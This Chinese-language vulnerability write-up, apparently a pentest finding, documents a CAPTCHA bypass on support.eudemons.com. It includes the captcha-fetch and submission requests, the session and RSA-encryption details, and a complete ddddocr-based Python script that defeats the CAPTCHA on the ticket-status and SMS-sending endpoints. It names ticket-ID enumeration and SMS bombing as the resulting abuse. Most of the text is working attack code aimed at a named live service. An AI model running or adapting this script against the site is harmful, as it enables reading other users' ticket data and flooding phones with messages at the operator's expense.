# support.eudemons.com 图形验证码 OCR 绕过（工单状态查询 / 短信下发）

## 结论一句话
`vcode.gif.ashx` 下发的 4 字符图形码（130x53，PNG）无有效防自动化措施，开源 `ddddocr` 离线识别即可通过；
同 Session 提交识别值后，`V3/Handler/Default.ashx` 的 `casecondition`（工单状态查询）与 `CrmsMobileSend`（短信下发）
都会从「驗證碼錯誤」推进到业务层响应 → 验证码防护失效。

## 前置条件
1. 同一个 `requests.Session`：验证码与 `ASP.NET_SessionId` 绑定，取图与提交必须同会话。
2. 本地 `ddddocr`（离线 ONNX 模型，无需联网）：`pip install ddddocr requests`。
3. 网关参数 `EncryptionVersion=1742801402` 必须带（取自页面/前端 JS）。
4. `url/email/mobile` 等参数按 `ParamsInfo` 规则做 RSA(PKCS1v15) 加密（4+4 随机字符填充）；
   直接提交明文手机号会被协商错误码 `10299` 拦下，加密后才进入业务层。
5. 请求头建议带 `X-Requested-With: XMLHttpRequest` 与对应页面 `Referer`。

## 取验证码
```http
GET /vcode.gif.ashx?pid=VerifyCode_Business_EnMyAccountSubmit&TextCount=4&t=<rand> HTTP/1.1
Host: support.eudemons.com
User-Agent: <UA>
```
响应：
```
HTTP/1.1 200 OK
Content-Type: image/x-png
Set-Cookie: ASP.NET_SessionId=...
```
`pid` 决定业务场景（工单提交用 `VerifyCode_Business_EnMyAccountSubmit`），`TextCount=4` 为长度。

## OCR 识别
```python
import ddddocr
ocr = ddddocr.DdddOcr(show_ad=False)
code = ocr.classification(png_bytes)   # 4 字符，大小写不敏感近似
```

## 提交（工单状态查询）
```http
POST /V3/Handler/Default.ashx HTTP/1.1
Host: support.eudemons.com
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Referer: https://support.eudemons.com/eo/EnMyAccountSubmitCaseCondition.htm

Action=casecondition&Business=enmyaccountsubmit&validater=<OCR>&escCaseId=123456&Rnd=0.95&EncryptionVersion=1742801402
```

## 完整脚本
```python
import random, time, requests, ddddocr

BASE = "https://support.eudemons.com"
PID  = "VerifyCode_Business_EnMyAccountSubmit"
ENCV = "1742801402"
UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36"

s = requests.Session()
s.headers.update({"User-Agent": UA, "X-Requested-With": "XMLHttpRequest",
                  "Referer": f"{BASE}/eo/EnMyAccountSubmitCaseCondition.htm"})
ocr = ddddocr.DdddOcr(show_ad=False)

def get_code():
    r = s.get(f"{BASE}/vcode.gif.ashx", params={
        "pid": PID, "TextCount": 4, "t": random.random()}, timeout=15)
    assert r.status_code == 200 and len(r.content) > 200, r.status_code
    return ocr.classification(r.content)

def case_condition(esc_id, validater=""):
    data = {"Action": "casecondition", "Business": "enmyaccountsubmit",
            "validater": validater, "escCaseId": str(esc_id),
            "Rnd": random.random(), "EncryptionVersion": ENCV}
    r = s.post(f"{BASE}/V3/Handler/Default.ashx", data=data, timeout=15)
    return r.status_code, r.text

# 1) 阴性对照：不带验证码 → 被拦截
print("control:", case_condition(123456, ""))
# 2) 取图识别再提交 → 进入业务层
code = get_code(); print("ocr:", code)
time.sleep(0.5)
print("bypass :", case_condition(123456, code))
```

## 判据（关键）
| 提交 | 返回 | 含义 |
|---|---|---|
| `validater=`（空） | `{"Code":20401,"Message":"驗證碼錯誤，請重新輸入"}` | 被验证码拦截（对照） |
| `validater=<OCR结果>` | `{"Code":20401,"Message":"申訴ID有誤!"}` | **验证码通过**，进入业务校验（工单 ID 不存在） |
| `validater=<OCR结果>` + 真实工单 ID | 业务数据（工单状态） | 可读他人/批量工单状态 |

> 两个响应 `Code` 都是 20401，**必须看 `Message`**：`驗證碼錯誤` vs `申訴ID有誤` 才是分支判据。

## 短信下发（同一图形码体系）
```http
POST /V3/Handler/Default.ashx
Content-Type: application/x-www-form-urlencoded

Action=CrmsMobileSend&Business=Crmsen&gameID=1&validater=<OCR>&areaCode=86&mobile=<RSA(手机号)>&verificationType=1&EncryptionVersion=1742801402
```
- 验证码通过后返回含 `TimesAvailable` / `MobileFormat` / `SentSuccessfully` 的业务结构；
- 明文 `mobile` → 被 `10299`（参数协商/加密校验）拦下；必须按前端 `ParamsInfo` 做 RSA 加密；
- 本轮仅验证到「验证码通过、进入业务层」，**未实际触发短信发送**；复现时注意短信是有副作用操作。

## 常见失败原因
- 换了 Session：验证码与 `ASP.NET_SessionId` 绑定，取图与提交必须同一会话。
- 识别误差：4 字符码偶有错识（样本 A242/ghvq/wbe/m2qs/e462），失败就重取一张再试，不要复用旧码。
- 缺 `EncryptionVersion`：返回错误码而非业务响应。
- 明文手机号/邮箱：被 `10299` 拦下，看起来像"接口不通"，实为加密参数没做。
- 工单 ID 用随机值：只会得到「申訴ID有誤!」，这正好是**验证码已通过**的正面证据。

## 影响
- 图形验证码对自动化完全失效 → 客服工单状态可被脚本化枚举（`escCaseId` 遍历）。
- 同体系保护短信下发接口 → 可批量触发短信，存在短信轰炸/费用滥用风险。
- 未取得后台权限；本条为验证码防护失效与业务接口可达性，不属于提权。
